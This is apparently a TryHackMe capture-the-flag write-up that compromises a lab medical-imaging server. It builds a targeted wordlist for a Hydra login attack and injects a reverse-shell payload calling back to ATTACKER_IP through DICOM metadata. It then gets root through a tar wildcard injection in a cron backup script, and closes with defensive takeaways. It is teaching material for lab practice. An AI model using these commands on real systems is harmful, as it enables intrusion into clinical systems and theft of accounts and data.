# Side Quest 3: Doctor's Orders

So today we are investigating **Side Quest 3: Doctor's Orders** from TryHackMe.

Sheriff Hashley tells us the story and now we proceed. First, we are given the machine IP by starting the lab. I tried entering the IP directly in the browser, but it timed out. After pinging the host to confirm it was alive, I ran an `nmap` scan and found HTTP running on **port `8080`**. Navigating to `http://<TARGET_IP>:8080` loaded the site.

![pic1](https://github.com/kabyoyo/tryhackme-writeups/blob/main/image/adventofcyber26/sidequest/3/1.png?raw=true)

### 1. OSINT & Targeted Password Attack
Looking around for hints on **TREKKIE**, I found a user named **Ridge Runner** who frequently walks around the clinic.

![pic2](https://github.com/kabyoyo/tryhackme-writeups/blob/main/image/adventofcyber26/sidequest/3/2.png?raw=true)

Checking his profile and three comments confirmed two key details:
* He reuses passwords across accounts.
* Several of his personal details are exposed publicly in his posts.

From another user's comment (**Phil**), I saw how he cracked someone's password using personal keywords combined with birth/current years, so I applied the same methodology here.

First, I scraped words from his profile using `cewl`:

```bash
cewl -d 2 -m 3 --lowercase -w words.txt http://<TARGET_IP>:8080/towncryer/member/RidgeRunner_8
```

Using his favorite word (`cherrypie`) paired with relevant years, I built a custom wordlist:

```bash
cat << 'EOF' > passwords.txt
cherrypie
Cherrypie
CherryPie
cherrypie84
cherrypie1991
Cherrypie1991
Cherrypie84
cherrypie2026
Cherrypie2026
EOF
```

Next, I inspected the Peakbook login form fields using `curl`:

```bash
curl -s http://<TARGET_IP>:8080/peakbook/ | grep -E 'form|input|name='
```

![pic3](https://github.com/kabyoyo/tryhackme-writeups/blob/main/image/adventofcyber26/sidequest/3/3.png?raw=true)

Testing a dummy POST request confirmed how the application responds to failed logins (`Incorrect`):

```bash
curl -s -X POST http://<TARGET_IP>:8080/peakbook/ --data "login=RidgeRunner_84&password=wrongpassword123"
```

With the form parameters and failure string confirmed, I ran **Hydra** against the login endpoint:

```bash
hydra -l RidgeRunner_84 -P passwords.txt <TARGET_IP> -s 8080 \
  http-post-form "/peakbook/:login=^USER^&password=^PASS^:F=Incorrect" -V
```

Hydra quickly recovered the valid password.

![pic4](https://github.com/kabyoyo/tryhackme-writeups/blob/main/image/adventofcyber26/sidequest/3/4.png?raw=true)

Logging in revealed his real identity (**Ban Dit**) and showed that he is friends with the doctor.

![pic5](https://github.com/kabyoyo/tryhackme-writeups/blob/main/image/adventofcyber26/sidequest/3/5.png?raw=true)

Reading their messages showed Ban Dit pressuring the doctor into doing shady work, and the doctor replied with a screenshot exposing the internal DICOM server details and **AE Titles**.

![pic6](https://github.com/kabyoyo/tryhackme-writeups/blob/main/image/adventofcyber26/sidequest/3/6.png?raw=true)

---

### 2. DICOM Enumeration & Metadata Command Injection
With both AE titles in hand (`HAYWRD_XR1` and `CCPACS7QK2XM4RT9`), I installed `dcmtk` and sent a `C-ECHO` verification request to confirm the DICOM association worked on port `11112`:

```bash
sudo apt install dcmtk -y
echoscu -v <TARGET_IP> 11112 -aet HAYWRD_XR1 -aec CCPACS7QK2XM4RT9
```

DICOM files carry structured metadata tags, including `(0008,0080) Institution Name`. Testing revealed that the receiver processed this field unsafely, allowing attacker-controlled metadata to reach a system shell context:

```python
payload = f"$(bash -c 'bash -i >& /dev/tcp/{ATTACKER_IP}/4444 0>&1')"
ds.InstitutionName = payload
```

My initial attempt returned status `0xa700` (`Refused: Out of Resources`). Running a clean control test (no injection, but including `StudyInstanceUID` and `SeriesInstanceUID`) confirmed the issue was missing required DICOM UID fields rather than the payload itself.

Rebuilding the malicious dataset with the required UIDs included, starting a Netcat listener, and sending the file gave us a reverse shell:

```bash
nc -lvnp 4444
python3 exploit_dicom.py
```

Stabilizing the shell and reading `user.txt`:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
whoami
id
cat /var/lib/orthanc/user.txt
```

---

### 3. Privilege Escalation (`tar` Wildcard Injection)
Local enumeration uncovered a backup script triggered every five minutes by a `root`-owned cron job:

```bash
cat /opt/cypher-imaging/bin/backup-archive.sh
cat /etc/cron.d/orthanc-backup
ls -la /var/lib/orthanc/archive/
```

Inside the script, `tar` was invoked with an unquoted wildcard (`*`) inside a directory writable by `orthanc`:

```bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

Because filenames starting with `--` are interpreted by `tar` as command-line flags (a classic GTFOBins wildcard injection vector), I planted two checkpoint option files along with a payload script:

```bash
cd /var/lib/orthanc/archive/
echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=sh backup.sh"
cat << 'EOF' > backup.sh
#!/bin/sh
cp /root/root.txt /var/lib/orthanc/archive/root_flag.txt
chmod 644 /var/lib/orthanc/archive/root_flag.txt
EOF
chmod +x backup.sh
```

Waiting for the next 5-minute cron execution copied the root flag into our readable directory:

```bash
cat /var/lib/orthanc/archive/root_flag.txt
```

---

### Key Takeaways
* **DICOM Exposure & Metadata Sanitization:** Medical imaging servers (PACS/Orthanc) should generally have strict network segmentation and AE Title allow-listing, and DICOM metadata tags should be sanitized rather than passed into shell commands.
* **Safe Wildcards in Cron Jobs:** Scripts running as `root` should avoid unquoted wildcards (`*`) in user-writable directories—using `./*` or passing `--` before file arguments prevents filenames from being parsed as command flags.
